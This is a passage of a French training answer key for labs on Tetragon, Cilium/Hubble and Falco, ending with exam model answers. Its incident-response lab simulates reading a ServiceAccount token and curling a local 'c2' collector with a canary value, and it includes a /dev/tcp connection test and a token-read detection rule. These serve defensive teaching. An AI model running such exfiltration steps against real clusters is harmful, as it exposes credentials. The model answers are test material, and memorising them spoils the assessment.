kubectl -n kube-system rollout status ds/tetragon --timeout=180s
kubectl get crd | grep -i tracingpolicy
kubectl run lab-tetragon --image=debian:12-slim --restart=Never --command -- sleep 3600
kubectl wait --for=condition=Ready pod/lab-tetragon --timeout=120s
```

Attendu : CRD `tracingpolicies.cilium.io` et `tracingpoliciesnamespaced.cilium.io` présentes ; pod Tetragon prêt. Pour le flux d'événements, dans un autre terminal :

```bash
kubectl exec -n kube-system ds/tetragon -c tetragon -- \
  tetra getevents -o compact --pods lab-tetragon
```

Si `tetra` n'est pas dans le conteneur, installez la CLI sur l'hôte et lisez le flux JSON de `export-stdout` :

```bash
kubectl logs -n kube-system -l app.kubernetes.io/name=tetragon -c export-stdout -f \
  | tetra getevents -o compact --pods lab-tetragon
```

En cas de `CrashLoopBackOff`, lisez `kubectl -n kube-system logs ds/tetragon -c tetragon --tail=100` : BTF absent, noyau trop ancien et programmes BPF trop volumineux sont les causes fréquentes.

### E.5.3 Observer les exécutions de processus

```yaml
apiVersion: cilium.io/v1alpha1
kind: TracingPolicy
metadata:
  name: lab-exec-observe
spec:
  kprobes:
    - call: "sys_execve"
      syscall: true
      args:
        - index: 0
          type: "string"
      selectors:
        - matchArgs:
            - index: 0
              operator: "Equal"
              values: ["/tmp/lab-exec"]
          matchActions:
            - action: Post
```

```bash
kubectl apply -f /tmp/lab-exec-observe.yaml
kubectl exec lab-tetragon -- sh -c \
  'printf "#!/bin/sh\necho lab-exec-ok\n" > /tmp/lab-exec; chmod +x /tmp/lab-exec'
kubectl exec lab-tetragon -- /tmp/lab-exec
kubectl exec lab-tetragon -- sh -c \
  'printf "#!/bin/sh\necho lab-ok\n" > /tmp/lab-ok; chmod +x /tmp/lab-ok; /tmp/lab-ok'
```

- `matchArgs` filtre l'argument 0, le chemin passé à `execve`, et `Post` produit un événement sans bloquer.
- Attendu : un événement `process_kprobe`/`exec` pour `sys_execve` avec `/tmp/lab-exec`, le pod `lab-tetragon`, le processus et son parent ; le script affiche `lab-exec-ok`.
- `/tmp/lab-ok` ne doit pas produire d'événement de cette politique : c'est le test négatif du sélecteur.
- Si le chargement échoue, vérifiez `kubectl describe tracingpolicy lab-exec-observe`. Selon l'architecture et le noyau, il peut falloir utiliser le symbole explicite `__x64_sys_execve` (x86_64) ou `__arm64_sys_execve` (arm64) avec `syscall: false` ; adaptez et documentez.

### E.5.4 Observer les accès fichier et les connexions réseau

Politique fichier :

```yaml
apiVersion: cilium.io/v1alpha1
kind: TracingPolicy
metadata:
  name: lab-file-observe
spec:
  kprobes:
    - call: "security_file_permission"
      syscall: false
      return: true
      args:
        - index: 0
          type: "file"
        - index: 1
          type: "int"
      returnArg:
        index: 0
        type: "int"
      selectors:
        - matchArgs:
            - index: 0
              operator: "Equal"
              values: ["/etc/shadow"]
            - index: 1
              operator: "Equal"
              values: ["4"]
          matchActions:
            - action: Post
```

```bash
kubectl apply -f /tmp/lab-file-observe.yaml
kubectl exec lab-tetragon -- cat /etc/shadow >/dev/null
echo "shadow_exit=$?"
kubectl exec lab-tetragon -- cat /etc/hostname >/dev/null
```

`security_file_permission` est un hook de vérification des permissions ; `MAY_READ` vaut `4`. `return: true` permet de capturer l'issue. Attendu : événement fichier pour `cat` et `/etc/shadow`, `shadow_exit=0` en root dans l'image ; pas d'événement pour `/etc/hostname`. **Pièges** : le chemin résolu peut différer dans un overlay ou un montage ; une lecture peut générer plusieurs événements ; si `/etc/shadow` est absent de l'image, la politique ne matche rien. Vérifiez avec `ls -l /etc/shadow` et adaptez.

Politique réseau :

```yaml
apiVersion: cilium.io/v1alpha1
kind: TracingPolicy
metadata:
  name: lab-net-observe
spec:
  kprobes:
    - call: "tcp_connect"
      syscall: false
      args:
        - index: 0
          type: "sock"
      selectors:
        - matchActions:
            - action: Post
```

```bash
kubectl apply -f /tmp/lab-net-observe.yaml
kubectl exec lab-tetragon -- bash -c \
  'timeout 2 bash -c "exec 3<>/dev/tcp/1.1.1.1/80" || true'
kubectl exec lab-tetragon -- sleep 1
```

Attendu : un événement réseau avec le pod, le processus `bash` et la destination `1.1.1.1:80` ; `sleep 1` n'en produit pas. La politique est globale et capture les connexions de tous les processus de l'hôte : acceptable sur kind pour le TP, à remplacer en production par un sélecteur de pod/namespace, un filtre de binaire ou une politique Cilium. Même si le réseau refuse la sortie, l'appel `tcp_connect` a eu lieu : l'événement prouve la tentative, pas le succès.

### E.5.5 Enforcement ciblé, preuve de non-impact et rollback

```yaml
apiVersion: cilium.io/v1alpha1
kind: TracingPolicy
metadata:
  name: lab-exec-enforce
spec:
  kprobes:
    - call: "sys_execve"
      syscall: true
      args:
        - index: 0
          type: "string"
      selectors:
        - matchArgs:
            - index: 0
              operator: "Equal"
              values: ["/tmp/lab-deny"]
          matchActions:
            - action: Sigkill
```

```bash
kubectl apply -f /tmp/lab-exec-enforce.yaml
kubectl exec lab-tetragon -- sh -c \
  'printf "#!/bin/sh\necho should-not-run\n" > /tmp/lab-deny; chmod +x /tmp/lab-deny'
kubectl exec lab-tetragon -- /tmp/lab-deny; echo "deny_exit=$?"
kubectl exec lab-tetragon -- /tmp/lab-ok; echo "ok_exit=$?"
kubectl exec lab-tetragon -- true; echo "alive_exit=$?"
```

Attendu : `deny_exit=137` (128 + signal 9) ou un message de terminaison par code 137 ; `should-not-run` ne s'affiche jamais ; `ok_exit=0` et `alive_exit=0`. Le test « voisin » est indispensable : si `/tmp/lab-ok` est tué, le sélecteur est trop large ou une autre politique s'applique.

**Rollback** : supprimez la politique d'enforcement (ou les deux politiques), vérifiez sa disparition, puis rejouez `/tmp/lab-deny` :

```bash
kubectl delete tracingpolicy lab-exec-enforce
kubectl get tracingpolicy
kubectl exec lab-tetragon -- /tmp/lab-deny; echo "after_rollback=$?"
```

Attendu : le script s'exécute de nouveau et affiche `should-not-run` (`after_rollback=0`). Conservez la sortie comme preuve de retour arrière. En production, la suppression du seul blocage peut rouvrir un chemin dangereux : elle doit être encadrée, journalisée et suivie d'une remédiation.

**Variantes** : `action: Signal` avec `argSig: 15` produit généralement un code 143, mais le processus peut ignorer SIGTERM. `Override` permet de forcer une valeur de retour (par exemple `argError: -1`) sur des fonctions injectables, mais exige `CONFIG_BPF_KPROBE_OVERRIDE`, un hook compatible et une revue de risque ; il ne s'utilise pas à l'échelle du cluster sans test. Un `Sigkill` sur `write` ne garantit pas que rien n'a été écrit : des octets peuvent déjà être en page cache ou sur disque. Pour empêcher une écriture, visez un hook de décision antérieur (LSM, `security_file_permission`, hook de filesystem) ou une action `Override` adaptée, après validation.

### E.5.6 Nettoyage, erreurs et validation

```bash
kubectl delete tracingpolicy lab-exec-observe lab-file-observe lab-net-observe lab-exec-enforce --ignore-not-found
kubectl delete pod lab-tetragon --ignore-not-found
helm uninstall tetragon -n kube-system
kind delete cluster --name lab-tetragon
rm -f /tmp/lab-exec-observe.yaml /tmp/lab-file-observe.yaml \
      /tmp/lab-net-observe.yaml /tmp/lab-exec-enforce.yaml
```

Erreurs fréquentes : politique globale non remarquée, oubli de `matchArgs`, test négatif non exécuté, `SIGKILL` attribué au mauvais processus, rollback non vérifié, oubli de supprimer les politiques cluster-scoped sur un cluster partagé. Critères de réussite : CRD présentes ; événements exec/fichier/réseau conformes ; cas négatifs absents ; code 137 pour `/tmp/lab-deny` ; `/tmp/lab-ok` et shell intacts ; retour arrière prouvé ; nettoyage complet.

## E.6 Corrigé du TP 5 — Cilium, Hubble, L3/L4, L7/DNS et WireGuard

### E.6.1 Ce qui est attendu

Le TP vérifie un cluster kind **sans CNI par défaut**, l'installation de Cilium avec Hubble, une politique L3/L4 en allow-list, un refus prouvé par Hubble, une politique L7 HTTP, un egress DNS filtré, puis l'activation optionnelle de WireGuard. Les politiques Cilium sont **cumulatives** : une politique plus ancienne ou plus large peut autoriser ce que vous croyez bloquer. Vérifiez toujours l'état effectif.

### E.6.2 Installation et connectivité initiale

```bash
cat > /tmp/lab-cilium-kind.yaml <<'YAML'
kind: Cluster
apiVersion: kind.x-k8s.io/v1alpha4
networking:
  disableDefaultCNI: true
  kubeProxyMode: "none"
  podSubnet: "10.244.0.0/16"
nodes:
  - role: control-plane
  - role: worker
YAML
kind create cluster --name lab-cilium --config /tmp/lab-cilium-kind.yaml
helm repo add cilium https://helm.cilium.io/ && helm repo update
helm install cilium cilium/cilium -n kube-system \
  --set kubeProxyReplacement=true \
  --set k8sServiceHost=lab-cilium-control-plane \
  --set k8sServicePort=6443 \
  --set ipam.mode=kubernetes \
  --set hubble.enabled=true \
  --set hubble.relay.enabled=true
cilium status --wait
```

Attendu : `Cilium: OK`, `Operator: OK`, `Hubble: OK`. Si `k8sServiceHost` ne résout pas, utilisez l'IP du conteneur control-plane. Un `CrashLoopBackOff` se diagnostique avec les logs de `ds/cilium -c cilium-agent`.

```bash
kubectl create namespace lab
kubectl -n lab run api --image=nginx:alpine --labels app=api --port=80
kubectl -n lab expose pod api --name=api --port=80 --target-port=80
kubectl -n lab run client --image=nicolaka/netshoot --labels app=client -- sleep 3600
kubectl -n lab wait --for=condition=Ready pod/api pod/client --timeout=120s
kubectl -n lab exec client -- curl -s -o /dev/null -w 'avant=%{http_code}\n' http://api/
```

Attendu : `avant=200`. Si ce test échoue, corrigez Cilium, les endpoints ou l'IPAM avant d'appliquer une politique.

### E.6.3 L3/L4 : autoriser le client, refuser l'intrus

```yaml
apiVersion: cilium.io/v1alpha2
kind: CiliumNetworkPolicy
metadata:
  name: api-allow-client
spec:
  endpointSelector:
    matchLabels:
      app: api
  ingress:
    - fromEndpoints:
        - matchLabels:
            app: client
      toPorts:
        - ports:
            - port: "80"
              protocol: TCP
```

```bash
# Enregistrez la politique api-allow-client ci-dessus dans /tmp/api-allow-client.yaml
kubectl -n lab apply -f /tmp/api-allow-client.yaml
kubectl -n lab exec client -- curl -s -o /dev/null -w 'client=%{http_code}\n' http://api/
kubectl -n lab run intruder --image=nicolaka/netshoot --labels app=intruder -- sleep 3600
kubectl -n lab wait --for=condition=Ready pod/intruder --timeout=120s
kubectl -n lab exec intruder -- curl -s -m 5 http://api/ || echo "intrus bloque (code=$?)"
cilium hubble port-forward >/dev/null 2>&1 &
hubble observe --namespace lab --verdict DROPPED --last 20
```

Attendu : `client=200` ; l'intrus échoue et Hubble montre un flux `DROPPED` `intruder -> api`, avec une raison de type `POLICY_DENIED` selon la version. La politique cible l'identité dérivée du label `app=api`, pas le nom du pod ni une IP. Le `port-forward` peut nécessiter quelques secondes ; vérifiez `hubble status` et tuez le processus à la fin.

**Point important sur le default deny** : lorsqu'une politique sélectionne un endpoint dans une direction, cette direction devient isolée et seuls les flux autorisés par l'union des politiques sont permis. Une politique qui ne contient que `ingress` n'isole pas nécessairement l'egress du même endpoint : pour bloquer les sorties, ajoutez une règle ou une politique d'egress explicite, éventuellement `egress: []`.

### E.6.4 L7 HTTP et egress DNS

Politique L7 :

```yaml
apiVersion: cilium.io/v1alpha2
kind: CiliumNetworkPolicy
metadata:
  name: api-allow-get-root
spec:
  endpointSelector:
    matchLabels:
      app: api
  ingress:
    - fromEndpoints:
        - matchLabels:
            app: client
      toPorts:
        - ports:
            - port: "80"
              protocol: TCP
          rules:
            http:
              - method: GET
                path: "/"
```

```bash
kubectl -n lab apply -f /tmp/api-allow-get-root.yaml
kubectl -n lab exec client -- curl -s -o /dev/null -w 'GET_root=%{http_code}\n' http://api/
kubectl -n lab exec client -- curl -s -o /dev/null -w 'GET_admin=%{http_code}\n' http://api/admin
kubectl -n lab exec client -- curl -s -o /dev/null -w 'POST_root=%{http_code}\n' -X POST http://api/
hubble observe --namespace lab --type l7 --last 20
```

Attendu : `GET_root=200`, `GET_admin=403`, `POST_root=403`. Un `404` sur `/admin` signifie que la requête a atteint nginx : la règle L7 n'est pas active ou la politique n'est pas appliquée. Les politiques L3/L4 et L7 se cumulent.

Egress DNS filtré :

```yaml
apiVersion: cilium.io/v1alpha2
kind: CiliumNetworkPolicy
metadata:
  name: client-egress-dns
spec:
  endpointSelector:
    matchLabels:
      app: client
  egress:
    - toEndpoints:
        - matchLabels:
            "k8s:io.kubernetes.pod.namespace": kube-system
            "k8s-app": kube-dns
      toPorts:
        - ports:
            - port: "53"
              protocol: UDP
          rules:
            dns:
              - matchPattern: "*.lab.svc.cluster.local."
    - toEndpoints:
        - matchLabels:
            app: api
      toPorts:
        - ports:
            - port: "80"
              protocol: TCP
```

```bash
kubectl -n lab apply -f /tmp/client-egress-dns.yaml
kubectl -n lab exec client -- nslookup api.lab.svc.cluster.local
kubectl -n lab exec client -- nslookup example.com || echo "DNS externe refuse (code=$?)"
kubectl -n lab exec client -- curl -s -o /dev/null -w 'apres_dns=%{http_code}\n' http://api/
hubble observe --namespace lab --protocol DNS --last 20
hubble observe --namespace lab --verdict DROPPED --last 30
```

Attendu : le nom interne résout ; `example.com` est refusé ; `apres_dns=200` car la seconde règle autorise l'egress vers `api`. Testez avec un nom jamais résolu auparavant : un cache DNS masquerait le refus. Si le résolveur utilise TCP pour une réponse tronquée, ajoutez une règle TCP/53 adaptée. Selon les versions, Hubble affiche les requêtes DNS sous forme de flux `l7`/`dns` avec verdict ; vérifiez aussi les DROPPED.

### E.6.5 Chiffrement WireGuard, rollback et nettoyage

```bash
helm upgrade cilium cilium/cilium -n kube-system --reuse-values \
  --set encryption.enabled=true --set encryption.type=wireguard
kubectl -n kube-system rollout status ds/cilium --timeout=180s
cilium status | grep -i -E 'encryption|wireguard|ipsec'
docker exec lab-cilium-worker ip -d link show cilium_wg0
kubectl -n lab exec client -- curl -s -o /dev/null -w 'chiffre=%{http_code}\n' http://api/
```

Attendu : `Encryption: Wireguard`, interface `cilium_wg0` présente, `chiffre=200`. Si WireGuard n'est pas disponible dans le noyau, l'option reste inactive ou l'agent échoue : lisez les logs. L'alternative IPsec se vérifie avec `ip xfrm state`. Le chiffrement ajoute du CPU et réduit le MTU utile ; mesurez les deux.

**Rollback des politiques** : supprimez les politiques dans l'ordre inverse, vérifiez `cilium policy get` et testez avec une **nouvelle** connexion. Les connexions déjà établies peuvent rester dans le suivi de connexion (conntrack) et donner une fausse impression de continuité. Avant une mise en production, vérifiez au minimum : inventaire des flux (Hubble), dépendances DNS, sondes de santé, métriques, contrôleurs d'ingress, accès API, hostNetwork, politiques Kubernetes `NetworkPolicy` coexistantes, et plan de rollback testé.

```bash
kubectl -n lab delete cnp --all
kubectl -n lab delete namespace lab --ignore-not-found
helm uninstall cilium -n kube-system
kill %1 2>/dev/null || true
kind delete cluster --name lab-cilium
rm -f /tmp/lab-cilium-kind.yaml /tmp/api-allow-get-root.yaml /tmp/client-egress-dns.yaml
```

Erreurs fréquentes : oublier `disableDefaultCNI` (deux CNI concurrents), tester avec une connexion déjà ouverte, croire qu'un `404` prouve le blocage L7, ignorer le cache DNS, oublier que les politiques se cumulent, ou oublier le port-forward Hubble. Critères de réussite : Cilium/Hubble prêts ; client autorisé et intrus refusé avec preuve `DROPPED` ; GET `/` 200, GET `/admin` et POST `/` 403 ; DNS interne autorisé et externe refusé ; WireGuard actif et trafic fonctionnel ; politiques retirées, port-forward arrêté et cluster supprimé.

## E.7 Corrigé du TP 6 — Chaîne d'attaque, détection croisée, confinement et rapport

### E.7.1 Ce qui est attendu

Le TP simule la lecture d'un jeton de ServiceAccount, l'exécution d'un outil réseau et un flux vers un service de collecte local. Il exige au moins trois sources de détection (Falco, Tetragon, Hubble), une collecte de preuves avant action, un confinement **sans destruction**, un rapport en UTC, des hashes et l'absence de secret en clair.

### E.7.2 Installation et préparation

Le cluster kind est créé sans CNI par défaut, avec Cilium/Hubble, Tetragon et Falco. Les versions et les valeurs Helm doivent être notées. La règle Falco du module 6 cible l'ouverture du jeton :

```yaml
- rule: IR Read ServiceAccount Token
  condition: >
    evt.type in (open, openat, openat2) and evt.is_open_read=true
    and fd.name contains "/var/run/secrets/kubernetes.io/serviceaccount/token"
    and container
  output: "IR token read (pod=%k8s.pod.name proc=%proc.name container=%container.name)"
  priority: CRITICAL
```

Vérifiez le chargement de la règle dans les logs Falco et le format JSON si vous l'activez. Le nom exact du champ de pod (`k8s.pod.name` ou `%k8s.pod.name` selon la version et le format de sortie) et la présence de `container` doivent être testés : une règle qui ne se charge pas ne détecte rien.

Créez le namespace, le ServiceAccount, le service de collecte `c2` et le pod `attacker` porteur du jeton :

```bash
kubectl create namespace ir-lab
kubectl -n ir-lab create sa attacker-sa
kubectl -n ir-lab run c2 --image=nginx:alpine --labels app=c2 --port=80
kubectl -n ir-lab expose pod c2 --name=c2 --port=80 --target-port=80
kubectl -n ir-lab run attacker --image=nicolaka/netshoot --labels app=attacker \
  --overrides='{"spec":{"serviceAccountName":"attacker-sa"}}' --command -- sleep 3600
kubectl -n ir-lab wait --for=condition=Ready pod/attacker pod/c2 --timeout=120s
```

La politique Tetragon d'observation du `curl` dans `ir-lab` :

```yaml
apiVersion: cilium.io/v1alpha1
kind: TracingPolicyNamespaced
metadata:
  name: ir-curl-exec
  namespace: ir-lab
spec:
  kprobes:
    - call: "sys_execve"
      syscall: true
      args:
        - index: 0
          type: "string"
      selectors:
        - matchArgs:
            - index: 0
              operator: "Postfix"
              values: ["/curl"]
          matchActions:
            - action: Post
```

Le pod `attacker` doit être créé avant l'attaque ; la politique doit être appliquée et vérifiée. Une politique namespacée sans namespace correct ne s'applique pas au pod.

### E.7.3 Simuler la chaîne et collecter les événements

```bash
kubectl -n ir-lab exec attacker -- sh -c '
  nslookup c2.ir-lab.svc.cluster.local
  TOKEN=$(head -c 24 /var/run/secrets/kubernetes.io/serviceaccount/token)
  printf "token_prefix_sha256="; printf "%s" "$TOKEN" | sha256sum
  curl -s -o /dev/null "http://c2/leak?d=CANARI"
  echo exfil_code=$?'
kubectl -n ir-lab logs c2 --tail=5
```

Attendu : `nslookup` résout `c2`, le hash du préfixe de jeton est calculé sans être publié, `exfil_code=0`, et nginx journalise une requête `GET /leak?d=CANARI`. Le module décrit une variante qui envoie les 24 premiers caractères du jeton ; le corrigé utilise un **canari** non secret après la lecture pour éviter de manipuler un secret réel. Si vous suivez la variante littérale, ne publiez jamais la valeur : notez « tronqué, hash » et nettoyez les logs du lab.

Collecte :

```bash
mkdir -p /tmp/ir-evidence
date -u +%Y-%m-%dT%H:%M:%SZ > /tmp/ir-evidence/collecte_utc.txt
kubectl -n ir-lab get pod attacker -o yaml > /tmp/ir-evidence/attacker-pod.yaml
kubectl -n ir-lab logs c2 > /tmp/ir-evidence/c2-nginx.log
kubectl -n falco logs ds/falco -c falco > /tmp/ir-evidence/falco.log
kubectl -n kube-system logs ds/tetragon -c export-stdout > /tmp/ir-evidence/tetragon.log
hubble observe --namespace ir-lab -o json --last 200 > /tmp/ir-evidence/hubble.json
sha256sum /tmp/ir-evidence/* > /tmp/ir-evidence/SHA256SUMS
```

Vérifiez les événements dans les sources :

| Source | Preuve attendue | Ce qu'elle prouve exactement |
|---|---|---|
| Falco | `IR token read`, priorité CRITICAL, pod `attacker`, processus de lecture | Une ouverture en lecture du chemin du jeton a été observée ; le contenu lu n'est pas dans l'alerte |
| Tetragon | `process_kprobe` pour `sys_execve`, `/usr/bin/curl`, pod `attacker`, parent `sh` | Le processus a appelé `execve` pour `curl` ; cela ne prouve pas que la requête a réussi |
| Hubble | flux `attacker -> c2:80` en `ALLOWED` | Le datapath Cilium a autorisé un flux réseau vers `c2` ; cela ne prouve pas le payload ni le succès applicatif |
| nginx `c2` | ligne d'accès `GET /leak?d=CANARI` (ou valeur tronquée et rédigée) | Le service de collecte a reçu une requête HTTP ; c'est la confirmation applicative, à rédiger |

Test négatif : `kubectl -n ir-lab exec attacker -- sleep 1` ne doit pas produire d'événement Tetragon pour `curl`. Notez l'heure UTC de chaque étape et les identifiants de pod (`pod UID`, `container ID`, `exec_id` si disponible). Ne vous contentez pas du nom de pod : un redémarrage peut réutiliser un nom.

### E.7.4 Confiner sans détruire

```yaml
apiVersion: cilium.io/v1alpha2
kind: CiliumNetworkPolicy
metadata:
  name: quarantine-attacker
spec:
  endpointSelector:
    matchLabels:
      app: attacker
  ingress: []
  egress: []
```

```bash
kubectl -n ir-lab apply -f quarantine-attacker.yaml
kubectl -n ir-lab exec attacker -- curl -s -m 3 http://c2/ || echo "egress_bloque=$?"
kubectl -n ir-lab get pod attacker -o wide
hubble observe --namespace ir-lab --verdict DROPPED --last 30
```

`ingress: []` et `egress: []` activent le refus par défaut pour cet endpoint. Attendu : le `curl` échoue, Hubble montre `DROPPED` `attacker -> c2`, et le pod reste `Running`. **Pièges** : le sélecteur `app=attacker` ne doit pas correspondre à d'autres pods ; les connexions existantes peuvent bénéficier du suivi de connexion, testez une nouvelle connexion ; si le pod est en `hostNetwork`, la politique Cilium peut ne pas s'appliquer comme attendu. Vérifiez `kubectl get cnp` et l'absence de politique plus permissive qui autoriserait encore le flux.

**Révocation du ServiceAccount** : après capture des preuves, retirez les permissions RBAC du SA, supprimez ou remplacez ses jetons/SA selon la procédure de la plateforme, et vérifiez avec `kubectl auth can-i --as=system:serviceaccount:ir-lab:attacker-sa ...`. Une révocation côté API ne supprime pas une copie déjà volée ni un jeton déjà exfiltré ; le confinement réseau et la rotation des secrets restent nécessaires. Ne supprimez pas le pod avant d'avoir collecté et hashé les preuves ; conservez la politique de quarantaine jusqu'à l'archivage ou remplacez-la par une isolation équivalente.

### E.7.5 Rapport, nettoyage et validation

Le rapport `/tmp/ir-evidence/rapport.md` doit contenir : résumé, périmètre, chronologie UTC avec source/pod/action/preuve, tableau ATT&CK (accès aux identifiants, exécution, éventuelle exfiltration), détections par source, ce qui est confirmé/dupliqué/manquant, action de confinement, preuve que le pod reste actif, hashes, limites et remédiations. Ajoutez une ligne de collecte et le hash du rapport :

```bash
date -u +%Y-%m-%dT%H:%M:%SZ >> /tmp/ir-evidence/rapport.md
sha256sum /tmp/ir-evidence/rapport.md >> /tmp/ir-evidence/SHA256SUMS
sha256sum -c /tmp/ir-evidence/SHA256SUMS
```

Nettoyage après archivage :

```bash
kubectl delete namespace ir-lab --ignore-not-found
helm uninstall falco -n falco
helm uninstall tetragon -n kube-system
helm uninstall cilium -n kube-system
kill %1 2>/dev/null || true
kind delete cluster --name lab-ir
rm -f /tmp/ir-kind.yaml /tmp/ir-falco-values.yaml
```

Erreurs fréquentes : supprimer le pod avant la collecte ; publier un jeton en clair ; confondre `ALLOWED` Hubble et exfiltration réussie ; oublier de hacher ; ne pas vérifier le test négatif ; quarantaine trop large ; oublier que le jeton peut rester valide après suppression du pod ou que le SA peut être utilisé ailleurs. Critères de réussite : trois sources corrélées avec pod et heure UTC ; preuves hashées ; confinement appliqué et `DROPPED` prouvé ; pod toujours `Running` ; rapport UTC/ATT&CK/remédiation ; aucun secret en clair.

## E.8 Examen — Partie 1 : corrigé des questions courtes

Chaque question vaut 2 points. Les réponses ci-dessous donnent le fond attendu ; une réponse d'examen doit tenir en 3 à 5 lignes, être justifiée et éviter les affirmations absolues. Les points sont perdus si la réponse cite un outil sans expliquer le compromis ou sans exemple.

### E.8.1 Question 1 — kprobe `vfs_write`, tracepoint et hook LSM

- **Kprobe sur `vfs_write`** : avantage, il peut inspecter les arguments internes du noyau (dont le fichier et le buffer) à un point précis et fonctionne sans modification du code noyau. Risque : le symbole n'est pas une ABI stable ; il peut être renommé, inliné ou changer de signature entre versions, et le coût est plus élevé qu'un tracepoint. Il faut aussi gérer les écritures partielles et les chemins overlay.
- **Tracepoint** : avantage, point d'API déclaré par le noyau, plus stable et généralement moins coûteux ; par exemple `sys_enter_write` donne le PID et le descripteur. Risque : la couverture est limitée aux points existants et le descripteur ne donne pas directement le chemin ; il peut manquer les écritures noyau ou les opérations passant par un autre appel.
- **Hook LSM** : avantage, placé au point de décision de sécurité, il voit le contexte de la permission et peut, avec BPF LSM, refuser l'opération. Risque : il exige `CONFIG_BPF_LSM`, `lsm=bpf` et un noyau adapté ; tous les hooks ne sont pas disponibles, et une politique trop large peut bloquer des opérations légitimes.
- **Choix pour le cas demandé** : pour détecter l'écriture d'un processus précis dans un fichier sensible, un hook LSM de permission de fichier est sémantiquement le plus adapté si l'environnement le permet ; sinon un kprobe `vfs_write` avec résolution du fichier et filtre de cgroup, en documentant la fragilité. Un tracepoint seul peut être insuffisant pour le chemin et la décision. Dans tous les cas, corrélez avec le PID/cgroup et testez les écritures partielles et les faux négatifs.

### E.8.2 Question 2 — maps, ring buffer et pertes

- Les **maps** sont des structures de données partagées entre le noyau et l'espace utilisateur : compteurs, filtres, allowlists, état par flux, configuration. Elles permettent d'agréger dans le noyau, de préférence par CPU pour réduire la contention.
- Le **ring buffer** (ou perf buffer selon l'API) transporte des événements variables du noyau vers l'utilisateur. Chaque événement coûte une réservation, une copie, une notification et un traitement ; un `count()` dans une map évite ce coût quand on n'a besoin que d'un total.
- Un buffer plus grand absorbe des **rafales**, mais ne garantit pas l'absence de perte : si le débit producteur dépasse durablement le consommateur, ou si le buffer est plein, `bpf_ringbuf_reserve` échoue ou des événements sont perdus. Il n'y a pas de backpressure universel vers le producteur noyau.
- Indicateurs à surveiller : compteurs de **pertes/drops** par source (Tetragon ringbuf drops, métriques Falco, messages `lost` de `bpftrace`), profondeur de file et retard du consommateur, CPU et taux d'occupation du buffer. Un `drops=0` sur un agent ne couvre pas les pertes du collecteur ou du SIEM.

### E.8.3 Question 3 — `modern_ebpf` contre `kmod`, exception Falco

- **`modern_ebpf`** : Falco charge des programmes eBPF compilés pour CO-RE et utilise le BTF du noyau ; pas de module noyau spécifique ni d'en-têtes à compiler, déploiement plus simple sur noyaux récents. Il faut un noyau compatible et du BTF ; certaines fonctionnalités ou noyaux anciens peuvent être limités.
- **`kmod`** : Falco compile et charge un module noyau (driver) contre les en-têtes du noyau cible ; utile sur les noyaux sans BTF ou plus anciens, mais il dépend des en-têtes, de la chaîne de compilation et de la version exacte du noyau ; il est plus intrusif et peut casser après mise à jour. Le choix doit être testé et documenté.
- **Exception étroite et expirante** : une exception large crée un angle mort permanent qu'un attaquant peut réutiliser (même binaire, même namespace, même chemin). Elle doit limiter les champs (binaire ou chemin, namespace, conteneur, arguments), être justifiée par un cas légitime et posséder un propriétaire.
- **Expiration** : une date de revue/expiration force la réévaluation du besoin, évite l'accumulation d'exceptions oubliées et permet de retirer le masquage après changement d'image ou de processus. Le suivi se fait dans le changement/Git et, si la version le permet, par une désactivation planifiée vérifiée ; ne pas supposer un champ natif d'expiration sans test.

### E.8.4 Question 4 — `Post`, `Sigkill`, `Override`

- **`Post`** : l'action laisse l'appel système se dérouler et émet un événement après ou autour du hook ; c'est de l'observation, sans blocage. Elle convient au diagnostic et à la détection.
- **`Sigkill`** : à l'événement, Tetragon envoie SIGKILL au processus courant. C'est un enforcement brutal, ciblé par un sélecteur ; le code de sortie est généralement 137. Il peut tuer un processus légitime si le sélecteur est trop large.
- **`Override`** : permet de forcer le résultat d'un appel (par exemple une erreur) au niveau d'un kprobe injectable ; il exige `CONFIG_BPF_KPROBE_OVERRIDE` et un hook compatible. Il peut empêcher l'opération avant son effet, contrairement à un kill tardif.
- **Pourquoi `Sigkill` sur `write` ne garantit pas l'absence d'écriture** : une partie des données peut déjà avoir été copiée en page cache, partiellement écrite ou soumise au filesystem avant le signal ; le signal tue le processus mais n'annule pas les effets déjà réalisés. Pour empêcher l'écriture, il faut intervenir à un hook de validation antérieur (LSM, permission fichier) ou utiliser `Override` correctement testé, et vérifier que l'opération n'a pas eu lieu.

### E.8.5 Question 5 — CiliumNetworkPolicy et identités

- Cilium associe à chaque endpoint une **identité de sécurité** dérivée de ses labels (et du namespace selon la configuration). Cette identité est stockée dans le datapath eBPF ; une politique `CiliumNetworkPolicy` sélectionne les endpoints par labels et autorise les flux selon les identités source/destination et les ports/protocoles.
- Pour une politique en allow-list qui sélectionne un endpoint dans une direction, cette direction devient isolée : seuls les flux explicitement autorisés par l'union des politiques sont autorisés. Il faut donc prévoir DNS, sondes de santé et flux légitimes, et vérifier l'effet des politiques cumulées.
- L'identité n'est pas une adresse IP : les IP de pods changent à chaque recréation, les Services subissent NAT, et une IP ne décrit pas les labels de sécurité. Une politique fondée sur l'IP serait cassée par la mobilité et pourrait être contournée par usurpation ou changement d'IP. Les règles CIDR restent possibles pour des cas précis, mais elles ne remplacent pas l'identité.
- La politique est appliquée dans le datapath (et via le proxy L7 pour HTTP/DNS), et Hubble expose le verdict et la raison. Vérifiez `cilium policy get`, les identités et les flux Hubble ; ne concluez pas depuis la seule création du manifeste.

### E.8.6 Question 6 — ce que Hubble voit et ne voit pas

- Hubble voit les **flux réseau observés par le datapath Cilium** : identités/labels des pods, namespaces, IP, ports, protocoles, direction, verdict (`ALLOWED`, `DROPPED`), raison de politique, et selon la configuration les événements DNS et L7 (HTTP/gRPC) lorsque la visibilité est activée. Il agrège via le relay.
- Deux preuves possibles : (1) `DROPPED` d'un intrus `app=intruder` vers `app=api:80` avec raison `POLICY_DENIED` ; (2) `ALLOWED` puis `DROPPED` pour un même flux `attacker -> c2`, ou un `GET /` autorisé et un `GET /admin` refusé en L7. Ce sont des preuves de décision réseau, pas de contenu applicatif.
- Il **ne voit pas** les appels système, les ouvertures de fichiers, les exécutions de processus, la mémoire ou les journaux applicatifs : pour cela il faut Falco, Tetragon, l'audit ou des logs. Il ne voit pas le payload TLS sans visibilité TLS configurée, ni les flux qui ne passent pas par Cilium (host, avant le datapath, autre CNI), et il ne prouve pas qu'un serveur a traité la requête.
- Un angle mort : l'exfiltration chiffrée vers Internet peut apparaître comme un flux `ALLOWED` vers un domaine sans révéler le contenu ; un flux droppé avant Cilium (pare-feu hôte, routage) ou un pod `hostNetwork` peut aussi échapper à Hubble. Il faut corréler avec DNS, SNI, journaux serveur, compteurs de bytes et l'audit.

### E.8.7 Question 7 — clés de corrélation et fenêtre temporelle

